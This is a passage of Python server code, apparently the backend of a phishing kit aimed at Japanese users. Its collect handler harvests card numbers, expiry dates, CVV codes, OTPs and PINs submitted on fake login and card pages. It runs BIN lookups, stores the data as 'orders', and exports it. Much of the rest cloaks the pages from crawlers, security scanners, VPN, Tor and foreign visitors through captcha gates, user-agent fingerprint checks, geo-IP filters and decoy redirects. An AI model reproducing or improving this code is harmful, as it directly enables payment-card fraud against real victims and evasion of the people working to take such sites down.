            site=str(params.get("site_abbreviation") or "").strip(),
            referer=str(referer or "").strip(),
            status=str(params.get("status") or ""),
            start=str(params.get("createdStartTime") or ""),
            end=str(params.get("createdEndTime") or ""),
        )
        if path == "/api/user/listData":
            try:
                page = max(1, int(params.get("page") or 1))
                page_size = min(500, max(1, int(params.get("pagesize") or 25)))
            except (TypeError, ValueError):
                return self.json(400, {"code": 400, "msg": "参数错误"})
            total, items = STORE.visitors_list(page=page, page_size=page_size, **filters)
            return self.json(200, {"code": 200, "msg": "ok",
                                   "data": {"total": total, "items": items, "page": page}})
        if path == "/api/user/export":
            items = STORE.visitors_all(**filters)
            return self.send_attachment(
                "orders.txt",
                orders_txt(items, {
                    "站点": filters.get("site") or "",
                    "域名": filters.get("referer") or "",
                    "关键字": filters.get("keyword") or "",
                    "状态": {"1": "已提交", "2": "已付卡", "0": "未提交"}.get(str(filters.get("status") or ""), ""),
                }),
                "text/plain; charset=utf-8",
            )
        if path == "/api/user/statistics":
            return self.json(200, {"code": 200, "msg": "ok", "data": STORE.order_stats()})
        if path == "/api/user/doEmpty":
            STORE.captures_clear()
            with STORE.connect() as db:
                deleted_v = db.execute("DELETE FROM visitors").rowcount
                db.execute("DELETE FROM payments")
            return self.json(200, {"code": 200, "deleted": deleted_v})
        return self.json(404, {"error": "request failed"})

    def api_blacklist_post(self, path, data):
        if path == "/api/blacklist/add":
            ip = str(data.get("ip", "")).strip()
            if not STORE.blacklist_add(ip, "manual", str(data.get("note", ""))):
                return self.json(400, {"error": "IP 格式不正确或已存在"})
            return self.json(200, {"ok": True})
        if path in ("/api/blacklist/update", "/api/blacklist/delete"):
            try:
                row_id = int(data.get("id", 0))
            except (TypeError, ValueError):
                return self.json(400, {"error": "request failed"})
            if path == "/api/blacklist/delete":
                return self.json(200, {"ok": STORE.blacklist_remove(row_id)})
            if not STORE.blacklist_update(row_id, str(data.get("ip", "")), str(data.get("note", ""))):
                return self.json(400, {"error": "更新失败：IP 格式不正确或记录不存在"})
            return self.json(200, {"ok": True})
        if path == "/api/blacklist/clear":
            return self.json(200, {"ok": True, "deleted": STORE.blacklist_clear()})
        return self.json(404, {"error": "request failed"})

    def api_config_post(self, path, data):
        if path == "/api/domains":
            return self.create_domain(data)
        if path == "/api/certificates":
            return self.issue_certificate(data)
        if path == "/api/projects/import":
            return self.import_project(data)
        if path == "/api/catalog/download":
            return self.download_catalog(data)
        if path == "/api/client/test-click":
            return self.client_test_click(data)
        if path == "/api/settings":
            data = dict(data)
            if "redirect_links" in data:
                data["redirect_links"] = normalize_redirect_links(data["redirect_links"])
            if "client_redirect_rules" in data:
                data["client_redirect_rules"] = normalize_client_rules(data["client_redirect_rules"])
            STORE.save_settings(data)
            return self.json(200, {"ok": True})
        return self.json(404, {"error": "request failed"})

    def do_DELETE(self):
        parsed = urlparse(self.path)
        if not self.require_auth():
            return
        match = re.fullmatch(r"/api/domains/([^/]+)", parsed.path)
        if match:
            return self.delete_domain(unquote(match.group(1)))
        match = re.fullmatch(r"/api/projects/(\d+)", parsed.path)
        if match:
            if not STORE.delete_project(int(match.group(1))):
                return self.json(404, {"error": "request failed"})
            return self.json(200, {"ok": True})
        self.json(404, {"error": "request failed"})

    def get_captcha(self):
        cleanup_memory()
        left, right = secrets.randbelow(8) + 1, secrets.randbelow(8) + 1
        operation = secrets.choice(("+", "+", "-"))
        if operation == "-" and right > left:
            left, right = right, left
        answer = left + right if operation == "+" else left - right
        captcha_id = secrets.token_urlsafe(18)
        with MEMORY_LOCK:
            CAPTCHAS[captcha_id] = {"answer": str(answer), "expires": time.time() + CAPTCHA_TTL}
        self.json(200, {"id": captcha_id, "question": f"{left} {operation} {right} = ?"})

    def login(self, data):
        ip = self.client_ip()
        now = time.time()
        with LOGIN_LOCK:
            state = LOGIN_FAILS.get(ip)
            if state and state.get("until", 0) > now:
                return self.json(429, {"error": "尝试过于频繁，请 10 分钟后再试"})

        def login_fail():
            with LOGIN_LOCK:
                state = LOGIN_FAILS.setdefault(ip, {"count": 0, "until": 0})
                state["count"] += 1
                if state["count"] >= LOGIN_MAX_FAILS:
                    state["until"] = time.time() + LOGIN_LOCK_SECONDS
                    state["count"] = 0

        captcha_id = str(data.get("captcha_id", ""))
        with MEMORY_LOCK:
            captcha = CAPTCHAS.pop(captcha_id, None)
        if not captcha or captcha["expires"] < time.time() or not hmac.compare_digest(
            str(data.get("captcha", "")).strip(), captcha["answer"]
        ):
            login_fail()
            return self.json(400, {"error": "request failed"})
        username = str(data.get("username", "")).strip()
        user = STORE.user(username)
        if not user or not verify_password(str(data.get("password", "")), user["password_hash"]):
            login_fail()
            time.sleep(0.25)
            return self.json(401, {"error": "用户名或密码错误"})
        with LOGIN_LOCK:
            LOGIN_FAILS.pop(ip, None)
        token = secrets.token_urlsafe(32)
        with MEMORY_LOCK:
            SESSIONS[token] = {"username": username, "expires": time.time() + SESSION_TTL}
        secure = "; Secure" if self.headers.get("X-Forwarded-Proto") == "https" else ""
        self.json(200, {"ok": True, "username": username}, {
            "Set-Cookie": f"gateway_session={token}; Path=/; Max-Age={SESSION_TTL}; HttpOnly; SameSite=Strict{secure}"
        })

    def track(self, event_type: str, source):
        domain = source.get("domain", [""])[0] if isinstance(source.get("domain"), list) else source.get("domain", "")
        domain = str(domain).lower().strip()
        if not DOMAIN_RE.match(domain):
            return self.json(400, {"error": "request failed"})
        path = source.get("path", [""])[0] if isinstance(source.get("path"), list) else source.get("path", "")
        client_type, _ = self.current_client()
        event_id = STORE.record_event(
            domain, event_type, self.client_ip(),
            self.headers.get("User-Agent", ""), str(path), client_type,
        )
        return self.json(201, {"ok": True, "id": event_id, "client_type": client_type}, {"Access-Control-Allow-Origin": "*"})

    def _request_domain(self) -> str:
        """当前请求归属的站点域名：Host 优先，预览路径兜底。"""
        host = self.headers.get("Host", "")
        domain = str((STORE.domain(host) or {}).get("domain") or "")
        if domain:
            return domain
        request_path = urlparse(self.path).path
        if request_path.startswith("/__preview/"):
            preview_host = unquote(request_path[len("/__preview/"):].split("/", 1)[0]).strip().lower()
            if preview_host and STORE.domain(preview_host):
                return preview_host
        return ""

    def client_visit(self, data):
        """访客落地：只登记一条 visitors（对齐原平台 /api/client/visit）。"""
        if not collect_rate_ok(self.client_ip()):
            return self.json(429, {"code": 429})
        if not isinstance(data, dict):
            return self.json(400, {"code": 400})
        domain = self._request_domain()
        site = str(data.get("site_code") or data.get("site_abbreviation") or "")[:128]
        uuid = str(data.get("uuid") or "").strip()[:64] or ("anon-" + self.client_ip())
        STORE.visitor_upsert(
            uuid=uuid, site=site, referer=domain or str(data.get("referer") or "")[:253],
            ip=self.client_ip(), ua=self.headers.get("User-Agent", ""),
            route=str(data.get("_route") or data.get("route") or "")[:512],
        )
        return self.json(200, {"code": 200, "msg": "ok"})

    def collect(self, data):
        """接收前台页面送来的提交（对齐原平台 /api/client/postData）。

        载荷：{uuid, site_code, action, _route, data:{字段...}, cardBIN}
        落库两块：
        - visitors：按 uuid 归并，data 里按步骤名（loginPage / cardPage / …）存 JSON
        - payments：认出的卡号 / 有效期 / CVV / OTP / PIN / 自定义码，带 BIN 识别结果
        另外保留一份原始快照进 captures，方便排查字段名对不上的站点。
        """
        ip = self.client_ip()
        if not collect_rate_ok(ip):
            return self.json(429, {"code": 429})
        if not isinstance(data, dict):
            return self.json(400, {"code": 400})
        raw_fields = data.get("data") if isinstance(data.get("data"), dict) else data.get("fields")
        clean_fields: dict[str, str] = {}
        if isinstance(raw_fields, dict):
            for key, value in raw_fields.items():
                if len(clean_fields) >= 60:
                    break
                name = str(key).strip()[:80]
                if not name:
                    continue
                if isinstance(value, (dict, list)):
                    value = json.dumps(value, ensure_ascii=False)
                clean_fields[name] = str(value)[:512]
        href = str(data.get("href") or "")[:1024]
        if not clean_fields and not href:
            return self.json(400, {"code": 400})
        # 空提交直接忽略：fields 里只有页脚语言下拉 / locale 之类默认值、
        # 没有任何用户输入时，不落 visitors / captures —— 数据中心不出现空订单。
        meaningful = {
            k: v for k, v in clean_fields.items()
            if not ("footer" in k.lower() or "sp_select" in k.lower()
                    or "language" in k.lower() or "locale" in k.lower())
        }
        if not meaningful:
            return self.json(200, {"code": 200, "msg": "ignored-empty", "id": 0,
                                   "visitor_id": 0, "payment_id": 0})
        domain = self._request_domain()
        if not domain:
            guess = str(data.get("domain") or "").strip().lower()
            if guess and STORE.domain(guess):
                domain = guess
        site = str(data.get("site_code") or data.get("site_abbreviation") or "")[:128]
        uuid = str(data.get("uuid") or "").strip()[:64] or ("anon-" + ip)
        action = str(data.get("action") or data.get("kind") or "page")[:64]
        route = str(data.get("_route") or data.get("path") or "")[:512]
        client_type, _ = self.current_client()
        try:
            step = max(0, min(99, int(str(data.get("step") or "0"))))
        except (TypeError, ValueError):
            step = 0

        # 1) 访客主记录
        visitor_id = STORE.visitor_upsert(
            uuid=uuid, site=site, referer=domain or str(data.get("referer") or "")[:253],
            ip=ip, ua=self.headers.get("User-Agent", ""), action=action, route=route,
            steps=clean_fields or None, card_bin=str(data.get("cardBIN") or "")[:16],
        )

        # 2) 卡料识别
        card_values = extract_card_values(clean_fields)
        payment_id = 0
        if card_values.get("ccard"):
            card_values.update(STORE.bin_lookup(card_values["ccard"]))
            payment_id = STORE.payment_add(
                uid=visitor_id, uuid=uuid, site=site, values=card_values,
                referer=domain or str(data.get("referer") or "")[:253], ip=ip,
            )
        elif card_values:
            latest = STORE.payment_latest(uuid)
            if latest:
                STORE.payment_update(latest["id"], card_values)
                payment_id = latest["id"]

        # 3) 原始快照（排查用）
        capture_id = STORE.add_capture(
            domain=domain or "unknown",
            path=route,
            href=href,
            step=step,
            fields_json=json.dumps(clean_fields, ensure_ascii=False),
            ip=ip,
            ua=self.headers.get("User-Agent", ""),
            client_type=client_type,
            language=str(data.get("lang") or "")[:64],
            timezone=str(data.get("tz") or "")[:64],
            screen=str(data.get("screen") or "")[:32],
            referer=str(data.get("referer") or "")[:1024],
            kind=action,
        )
        return self.json(200, {
            "code": 200, "msg": "ok", "id": capture_id,
            "visitor_id": visitor_id, "payment_id": payment_id,
        })

    def issue_verified_cookie(self, domain: str):
        """Sign a short-lived verification receipt bound to this domain."""
        return self.issue_signed_cookie(CAPTCHA_COOKIE, {"d": domain, "t": int(time.time())})

    def issue_signed_cookie(self, name: str, payload: dict) -> str:
        """Sign an arbitrary receipt so one verifier can serve several cookies."""
        body = base64.urlsafe_b64encode(
            json.dumps(payload).encode()).decode().rstrip("=")
        signature = hmac.new(CAPTCHA_SECRET, body.encode(), hashlib.sha256).hexdigest()[:32]
        return f"{body}.{signature}"

    def read_signed_cookie(self, name: str) -> dict:
        """Return the decoded payload of a signed cookie, or {} when invalid."""
        raw = self.cookie_value(name)
        if not raw:
            return {}
        body, _, signature = raw.rpartition(".")
        if not body or not signature:
            return {}
        expected = hmac.new(CAPTCHA_SECRET, body.encode(), hashlib.sha256).hexdigest()[:32]
        if not hmac.compare_digest(signature, expected):
            return {}
        try:
            padded = body + "=" * (-len(body) % 4)
            return json.loads(base64.urlsafe_b64decode(padded.encode()).decode())
        except (ValueError, TypeError):
            return {}

    def verification_valid(self, domain: str) -> bool:
        """Check the receipt: signature, domain match and freshness."""
        payload = self.read_signed_cookie(CAPTCHA_COOKIE)
        if not payload:
            return False
        if payload.get("d") != domain:
            return False
        return int(time.time()) - int(payload.get("t", 0)) <= self.captcha_ttl()

    def flow_valid(self, domain: str) -> bool:
        """Check the login receipt issued by /flow/login."""
        payload = self.read_signed_cookie(FLOW_COOKIE)
        if not payload or payload.get("d") != domain:
            return False
        return int(time.time()) - int(payload.get("t", 0)) <= self.captcha_ttl()

    def captcha_ttl(self) -> int:
        raw = int(STORE.get_settings().get("captcha_ttl_seconds") or CAPTCHA_TTL_DEFAULT)
        return min(max(raw, 300), 30 * 24 * 3600)

    def captcha_max_tries(self) -> int:
        raw = int(STORE.get_settings().get("captcha_max_tries") or CAPTCHA_MAX_TRIES_DEFAULT)
        return min(max(raw, 1), 10)

    def cookie_value(self, name: str) -> str:
        raw = self.headers.get("Cookie", "")
        for part in raw.split(";"):
            key, _, value = part.strip().partition("=")
            if key == name:
                return unquote(value)
        return ""

    def verification_bypassed(self, domain: dict) -> bool:
        """Decide whether this document request may skip human verification.

        验证关闭时直接放行；爬虫在更前面的 guard 层已被 302/403 处理，
        这里的 bot 分支只是防御纵深（万一未来 guard 放行爬虫）。
        """
        settings = STORE.get_settings()
        if not settings.get("captcha_enabled"):
            return True
        client_type, _ = self.current_client()
        if client_type == CLIENT_BOT:
            return True
        return self.verification_valid(domain["domain"])

    def flow_page_blocked(self, domain: dict, relative: str) -> bool:
        """Return True when a guarded page is opened without the login receipt.

        This is what stops "verify once, then jump straight to step 3": the
        update page and the QR page are only reachable after /flow/login.
        Only active while human verification is on — with it disabled nobody
        ever earns the receipt, so gating would lock the site shut.
        """
        if not STORE.get_settings().get("captcha_enabled"):
            return False
        name = relative.rsplit("/", 1)[-1]
        if name not in FLOW_GUARDED_PAGES:
            return False
        return not self.flow_valid(domain["domain"])

    def flow_login(self):
        """Issue the login receipt that unlocks the pages behind the login form.

        The login page calls this over fetch before navigating on, so the step
        order is enforced by the server rather than by the page's own links.
        """
        domain_row = STORE.domain(host_only(self.headers.get("Host", ""))) or (
            STORE.domain(self._preview_host) if self._preview_host else None
        )
        if not domain_row:
            return self.send_error(404)
        if not self.verification_valid(domain_row["domain"]):
            return self.json(403, {"ok": False, "error": "VERIFICATION_REQUIRED"})
        cookie = self.issue_signed_cookie(
            FLOW_COOKIE, {"d": domain_row["domain"], "t": int(time.time())})
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header(
            "Set-Cookie",
            f"{FLOW_COOKIE}={cookie}; Path=/; Max-Age={self.captcha_ttl()}; "
            "HttpOnly; SameSite=Lax",
        )
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(b'{"ok":true}')

    def redirect_to_entry(self):
        """Send the visitor back to the entry page to resume the flow.

        In local preview mode the entry lives under the /__preview/<domain>/
        namespace, so the target has to carry that prefix.
        """
        target = (self.verification_prefix() or "") + "/"
        self.send_response(302)
        self.send_header("Location", target)
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    def verification_prefix(self) -> str:
        """URL prefix for the verification endpoints (empty in normal serving)."""
        return f"/__preview/{self._preview_host}" if self._preview_host else ""

    def captcha_page(self, domain: dict):
        """Render the verification interstitial for this domain."""
        challenge = new_captcha_challenge(self.client_ip())
        project = STORE.project(domain.get("project_id")) if domain.get("project_id") else None
        slug = (project or {}).get("slug", "")
        prefix = self.verification_prefix()
        page = build_captcha_page(
            challenge, slug, tries_left=self.captcha_max_tries(),
            verify_url=prefix + "/captcha/verify",
            go_url=prefix + "/captcha/go/", prefix=prefix,
        )
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(page)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(page)

    def captcha_verify(self, data):
        """Validate the clicked positions and hand back a one-shot token."""
        challenge_id = str(data.get("captchaId", ""))
        token = str(data.get("token", ""))
        positions = data.get("clickedPositions")
        if not verify_captcha_signature(token) or token.split(".")[0] != challenge_id:
            return self.json(400, {"success": False, "error": "INVALID_TOKEN",
                                   "message": "確認セッションが無効です。ページを再読み込みしてください。"})
        challenge = get_captcha_challenge(challenge_id)
        if not challenge:
            return self.json(410, {"success": False, "error": "CAPTCHA_EXPIRED",
                                   "message": "確認の有効期限が切れました。ページを再読み込みしてください。"})
        client_ip = self.client_ip()
        # 防线1：挑战与提交者 IP 绑定（打码农场/跨机提交直接失效）
        if challenge.get("ip") != client_ip:
            return self.json(403, {"success": False, "error": "IP_MISMATCH",
                                   "message": "確認セッションが無効です。ページを再読み込みしてください。"})
        # 防线3：最短提交间隔（页面渲染后 2 秒内提交 = 脚本特征）
        if time.time() - challenge.get("created_at", 0) < CAPTCHA_MIN_SUBMIT_SECONDS:
            return self.json(429, {"success": False, "error": "TOO_FAST",
                                   "message": "操作が速すぎます。もう一度お試しください。"})
        # 防线4：工作量证明（页面 JS 后台预计算，真人无感；纯 HTTP 脚本无法提交）
        if not solve_captcha_pow(challenge.get("pow", ""), str(data.get("powNonce", ""))):
            rotated = secrets.token_hex(8)
            with CAPTCHA_LOCK:
                challenge["pow"] = rotated
            return self.json(400, {"success": False, "error": "POW_REQUIRED",
                                   "powChallenge": rotated,
                                   "message": "確認を開始できませんでした。ページを再読み込みしてください。"})
        # 防线2：IP 级失败冷却（失败越多等待越长，成功后清零）
        cooldown = captcha_cooldown_remaining(client_ip)
        if cooldown > 0:
            return self.json(429, {"success": False, "error": "COOLDOWN", "retryAfter": cooldown,
                                   "message": f"試行回数が多いため、あと {cooldown} 秒お待ちください。"})
        if not isinstance(positions, list) or not all(isinstance(item, int) for item in positions):
            return self.json(400, {"success": False, "error": "INVALID_SELECTION",
                                   "message": "選択内容が正しくありません。"})
        max_tries = self.captcha_max_tries()
        if sorted(set(positions)) != challenge["answer"]:
            with CAPTCHA_LOCK:
                challenge["tries"] += 1
                tries = challenge["tries"]
                if tries >= max_tries:
                    CAPTCHA_CHALLENGES.pop(challenge_id, None)
            captcha_register_fail(client_ip)
            rotated = secrets.token_hex(8)
            with CAPTCHA_LOCK:
                challenge["pow"] = rotated
            retry_after = captcha_cooldown_remaining(client_ip)
            if tries >= max_tries:
                return self.json(429, {
                    "success": False, "error": "MAX_ATTEMPTS_EXCEEDED", "triesLeft": 0,
                    "powChallenge": rotated,
                    "message": "確認に失敗した回数が上限に達しました。しばらくしてからもう一度お試しください。",
                })
            return self.json(200, {
                "success": False, "error": "VERIFICATION_FAILED", "triesLeft": max_tries - tries,
                "powChallenge": rotated, "retryAfter": retry_after,
                "message": "選択が正しくありません。盾のアイコンだけをすべて選び直してください。",
            })
        redirect_token = secrets.token_urlsafe(18)
        captcha_clear_fails(client_ip)
        with CAPTCHA_LOCK:
            CAPTCHA_CHALLENGES.pop(challenge_id, None)
            REDIRECTS[redirect_token] = {
                "domain": self.verification_domain or "",
                "created_at": time.time(), "used": False,
            }
            prune_redirects()
        return self.json(200, {
            "success": True, "redirectToken": redirect_token,
            "message": "確認が完了しました。転送しています...",
        })

    def captcha_go(self, token: str):
        """Consume the one-shot token and set the verification cookie."""
        with CAPTCHA_LOCK:
            entry = REDIRECTS.get(token)
            if not entry or entry.get("used"):
                entry = None
            else:
                entry["used"] = True
            prune_redirects()
        if not entry:
            return self.json(410, {"success": False, "error": "TOKEN_INVALID",
                                   "message": "確認結果の有効期限が切れました。もう一度お試しください。"})
        cookie = self.issue_verified_cookie(entry["domain"])
        self.send_response(302)
        self.send_header("Location", "/")
        self.send_header(
            "Set-Cookie",
            f"{CAPTCHA_COOKIE}={cookie}; Path=/; Max-Age={self.captcha_ttl()}; HttpOnly; SameSite=Lax",
        )
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    def client_probe_page(self, domain: dict):
        """Render the invisible timezone probe and hand out a one-shot token."""
        token = new_env_challenge(self.client_ip())
        prefix = self.verification_prefix()
        page = build_client_probe_page(prefix, token)
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(page)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(page)

    def client_env_report(self, data):
        """Receive the probe result, sign it server-side, issue env cookie."""
        token = str(data.get("token", ""))
        tz = str(data.get("tz", "")).strip()[:64]
        langs = str(data.get("langs", "")).strip()[:200]
        tp_raw = data.get("tp")
        try:
            tp = int(tp_raw) if tp_raw not in (None, "") else None
        except (TypeError, ValueError):
            tp = None
        gl = str(data.get("gl", "")).strip()[:120]
        ip = self.client_ip()
        with ENV_LOCK:
            entry = ENV_CHALLENGES.pop(token, None)
        if not entry or entry.get("ip") != ip or time.time() - entry["created_at"] > ENV_CHALLENGE_TTL:
            return self.json(400, {"ok": False, "error": "TOKEN_INVALID"})
        if not tz:
            return self.json(400, {"ok": False, "error": "NO_TZ"})
        cookie = self.issue_signed_cookie(ENV_COOKIE, {"tz": tz, "ls": langs, "tp": tp, "gl": gl, "t": int(time.time())})
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header(
            "Set-Cookie",
            f"{ENV_COOKIE}={cookie}; Path=/; Max-Age={self.captcha_ttl()}; HttpOnly; SameSite=Lax",
        )
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(b'{"ok":true}')

    def route_captcha(self, path: str, query: dict):
        """Dispatch the verification endpoints and their static images."""
        if path in ("/captcha/security.png", "/captcha/captcha-decoy.png"):
            return self.serve_captcha_asset(path.rsplit("/", 1)[-1])
        domain_row = STORE.domain(host_only(self.headers.get("Host", ""))) or (
            STORE.domain(self._preview_host) if self._preview_host else None
        )
        if not domain_row:
            return self.send_error(404)
        self.verification_domain = domain_row["domain"]
        if path in ("/captcha", "/captcha/"):
            return self.captcha_page(domain_row)
        match = re.fullmatch(r"/captcha/go/([A-Za-z0-9_-]{8,64})", path)
        if match:
            return self.captcha_go(match.group(1))
        return self.send_error(404)

    def serve_captcha_asset(self, name: str):
        file_path = (CAPTCHA_CELLS_DIR / name).resolve()
        if CAPTCHA_CELLS_DIR.resolve() not in file_path.parents or not file_path.is_file():
            return self.send_error(404)
        try:
            content = file_path.read_bytes()
        except OSError:
            return self.send_error(404)
        self.send_response(200)
        self.send_header("Content-Type", mimetypes.guess_type(str(file_path))[0] or "image/png")
        self.send_header("Content-Length", str(len(content)))
        self.send_header("Cache-Control", "public, max-age=86400")
        self.end_headers()
        self.wfile.write(content)



    def current_client(self):
        """Detect the visitor's client type from the request User-Agent."""
        return classify_client(self.headers.get("User-Agent", ""))

    def pre_gate_redirect_target(self) -> str:
        """前置拦截（黑名单/频率/爬虫/设备/语言/时区）与点击黑名单共用的跳转地址。

        优先「爬虫跳转地址」，未配置回落「拦截后跳转地址」，再无则空（调用方 403）。
        """
        settings = STORE.get_settings()
        if settings.get("bot_redirect_enabled"):
            url = str(settings.get("bot_redirect_url", "")).strip()
            if urlparse(url).scheme in ("http", "https"):
                return url
        url = str(settings.get("redirect_url", "")).strip()
        if urlparse(url).scheme in ("http", "https"):
            return url
        return ""

    def block_redirect(self, reason: str, client_type: str = "") -> None:
        """拦截后统一跳转：配了跳转地址就走 302，没配就 403。

        点击黑名单、访问黑名单、频率封锁、机器人检测、浏览器时区这 5 个拦截点
        以前各自复制了一份这段分支，改一个 header 要改 5 处。
        顺带统计连续被拒次数：10 分钟内 5 次 → 自动小黑屋 2 小时。
        """
        if STORE.reject_streak_hit(self.client_ip()):
            STORE.auto_ban(self.client_ip())
        target = self.pre_gate_redirect_target()
        if not target:
            self.send_error(403)
            return
        self.send_response(302)
        self.send_header("Location", target)
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    def ua_rotation_hit(self) -> bool:
        """同一 IP 短时间内轮换多个设备指纹 → 爬虫。

        一台真实设备只有一个平台、一个系统/浏览器版本；同一个 IP 在
        10 分钟内出现 Android+iOS 跨平台 UA、同平台多个版本号、或
        3 种以上 UA，就是自动化工具在用 UA 池伪造多设备踩点
        （实测日本爬虫池 38 分钟换 8 个 Chrome 版本 + 多个 iOS 版本）。
        """
        ua = self.headers.get("User-Agent", "")
        if not ua:
            return False
        ip = self.client_ip()
        try:
            with STORE.connect() as db:
                rows = db.execute(
                    "SELECT DISTINCT ua FROM events WHERE ip=? AND event_type IN ('visit','rejected') "
                    "AND ua<>'' AND julianday(created_at) >= julianday('now','-10 minutes')",
                    (ip,),
                ).fetchall()
        except sqlite3.DatabaseError:
            return False
        pool = [row["ua"] for row in rows] + [ua]
        ua_set = {u.lower() for u in pool}
        ios_versions = {m.group(1) for u in pool for m in [re.search(r"iphone os ([\d_]+)", u, re.I)] if m}
        chrome_versions = {m.group(1) for u in pool for m in [re.search(r"chrome/(\d+)", u, re.I)] if m}
        platforms = set()
        for u in ua_set:
            if "android" in u:
                platforms.add("android")
            if "iphone" in u or "ipad" in u:
                platforms.add("ios")
        if len(ua_set) >= 2 and len(platforms) >= 2:
            return True
        if len(ios_versions) >= 2 or len(chrome_versions) >= 3:
            return True
        if len(ua_set) >= 3:
            return True
        return False

    def ua_version_conflict(self) -> bool:
        """UA 内部 iOS 版本与 Safari Version 对不上 → 伪造设备。

        真实 iPhone Safari 的 UA 中两个版本永远同主版本
        （iPhone OS 18_6 ... Version/18.6）；爬虫拼装时经常写错
        （iPhone OS 18_7 + Version/27.2）。只比 UA 内部两个数字，
        不依赖当前最新版本，永不过时；不带 Version/ 的 WebView 不判。
        """
        ua = self.headers.get("User-Agent", "")
        ios_match = re.search(r"iphone os ([\d_]+)", ua, re.I)
        ver_match = re.search(r"version/([\d.]+)", ua, re.I)
        if not ios_match or not ver_match:
            return False
        ios_major = ios_match.group(1).split("_")[0]
        safari_major = ver_match.group(1).split(".")[0]
        return bool(ios_major) and bool(safari_major) and ios_major != safari_major

    def guard_decision(self):
        # 黑名单 IP 直接短路：不查 IPRegistry、不算语言，省配额且零延迟拒绝
        ip_now = self.client_ip()
        STORE.ensure_blacklist_cache()
        if ip_now in BLACKLIST_CACHE:
            return {
                "allowed": False, "reasons": ["blacklist"], "redirect_url": "",
                "country": None, "registry_error": "",
                "client_type": CLIENT_BLACKLIST, "client_label": CLIENT_LABELS[CLIENT_BLACKLIST],
                "client_reasons": ["in_blacklist"], "is_bot": False,
            }
        settings = STORE.get_settings()
        ua = self.headers.get("User-Agent", "").lower()
        client_type, client_reasons = self.current_client()
        reasons = []
        # 同 IP 轮换设备指纹 = 爬虫在换 UA 池（跨平台/多版本/3 种以上 UA）。
        # 独立于其他层先判定：即使已被 desktop/bot 拦下，也要记上这个标签，
        # 后台统计才能看到真实爬虫数（原来被 not reasons 短路，永远 0 命中）。
        if self.ua_rotation_hit():
            reasons.append("ua_rotation")
        # UA 内部 iOS 版本与 Safari Version 对不上 = 伪造 UA
        if self.ua_version_conflict():
            reasons.append("ua_fake")
        is_android = "android" in ua
        is_ios = bool(re.search(r"iphone|ipad|ipod", ua) or ("macintosh" in ua and "mobile" in ua))
        is_mobile = is_android or is_ios or "mobile" in ua
        if settings.get("block_desktop") and not is_mobile:
            reasons.append("desktop")
        if settings.get("block_ios") and is_ios:
            reasons.append("ios")
        if settings.get("block_android") and is_android:
            reasons.append("android")

        is_bot = client_type == CLIENT_BOT
        if is_bot and not reasons:
            reasons.append("bot")

        # 浏览器语言拦截：仅放行白名单语言（依据 Accept-Language，服务端可判）
        if bool(settings.get("browser_lang_check")) and not reasons:
            lang_wl = {str(x).strip().lower() for x in (settings.get("browser_lang_whitelist") or [])
                       if str(x).strip()}
            if lang_wl:
                offered = parse_accept_languages(self.headers.get("Accept-Language", ""))
                if not any(tag in lang_wl or tag.split("-")[0] in lang_wl for tag in offered):
                    reasons.append("browser_lang")

        registry = None
        registry_error = ""
        key = str(settings.get("ipregistry_api_key", "")).strip()
        whitelist = {item for item in re.split(r"[\s,]+", str(settings.get("country_whitelist", "")).upper()) if item}
        blacklist = {item for item in re.split(r"[\s,]+", str(settings.get("country_blacklist", "")).upper()) if item}
        security_enabled = bool(settings.get("ipregistry_enabled"))
        selected_ip_types = set(settings.get("blocked_ip_types", []) or [])
        selected_threats = set(settings.get("blocked_threats", []) or [])
        needs_registry = bool(whitelist or blacklist or (security_enabled and (selected_ip_types or selected_threats)))
        if not reasons and needs_registry:
            if not key:
                registry_error = "IPRegistry API Key 未配置"
            else:
                ip = self.client_ip()
                url = f"https://api.ipregistry.co/{ip}?key={key}"
                try:
                    request = urllib.request.Request(url, headers={"Accept": "application/json", "User-Agent": "GatewayConsole/1.0"})
                    with urllib.request.urlopen(request, timeout=6) as response:
                        registry = json.loads(response.read().decode("utf-8"))
                    country = str(registry.get("location", {}).get("country", {}).get("code", "")).upper()
                    if whitelist and country not in whitelist:
                        reasons.append("country_not_allowed")
                    if country and country in blacklist:
                        reasons.append("country_blocked")
                    if security_enabled:
                        security = registry.get("security", {}) or {}
                        type_fields = {"proxy": "is_proxy", "vpn": "is_vpn", "anonymous": "is_anonymous", "relay": "is_relay", "cloud": "is_cloud_provider"}
                        threat_fields = {"threat": "is_threat", "abuser": "is_abuser", "attacker": "is_attacker", "bogon": "is_bogon", "tor": "is_tor"}
                        for selected, fields, prefix in (
                            (selected_ip_types, type_fields, "network"),
                            (selected_threats, threat_fields, "threat"),
                        ):
                            for name in selected or []:
                                if security.get(fields.get(name, "")) is True:
                                    reasons.append(f"{prefix}:{name}")
                except (urllib.error.URLError, TimeoutError, ValueError, json.JSONDecodeError) as exc:
                    registry_error = str(exc)

        fail_open = bool(settings.get("ipregistry_fail_open"))
        return {
            "allowed": not reasons and (not registry_error or fail_open),
            "reasons": reasons + (["ipregistry_unavailable"] if registry_error else []),
            "redirect_url": str(settings.get("redirect_url", "")).strip(),
            "country": registry and registry.get("location", {}).get("country", {}).get("code", ""),
            "registry_error": registry_error,
            "client_type": client_type,
            "client_label": CLIENT_LABELS[client_type],
            "client_reasons": client_reasons,
            "is_bot": is_bot,
        }

    def guard_check(self, query):
        decision = self.guard_decision()
        if decision["registry_error"]:
            return self.json(502, {"error": "IPRegistry 检测暂时不可用", "detail": decision["registry_error"]})
        decision.pop("registry_error", None)
        return self.json(200, decision)

    def ipregistry_status(self):
        key = str(STORE.get_settings().get("ipregistry_api_key", "")).strip()
        if not key:
            return self.json(200, {"configured": False, "remaining": None})

        request = urllib.request.Request(
            f"https://api.ipregistry.co/?key={quote(key, safe='')}",
            headers={"Accept": "application/json", "User-Agent": "GatewayConsole/1.0"},
        )
        try:
            with urllib.request.urlopen(request, timeout=8) as response:
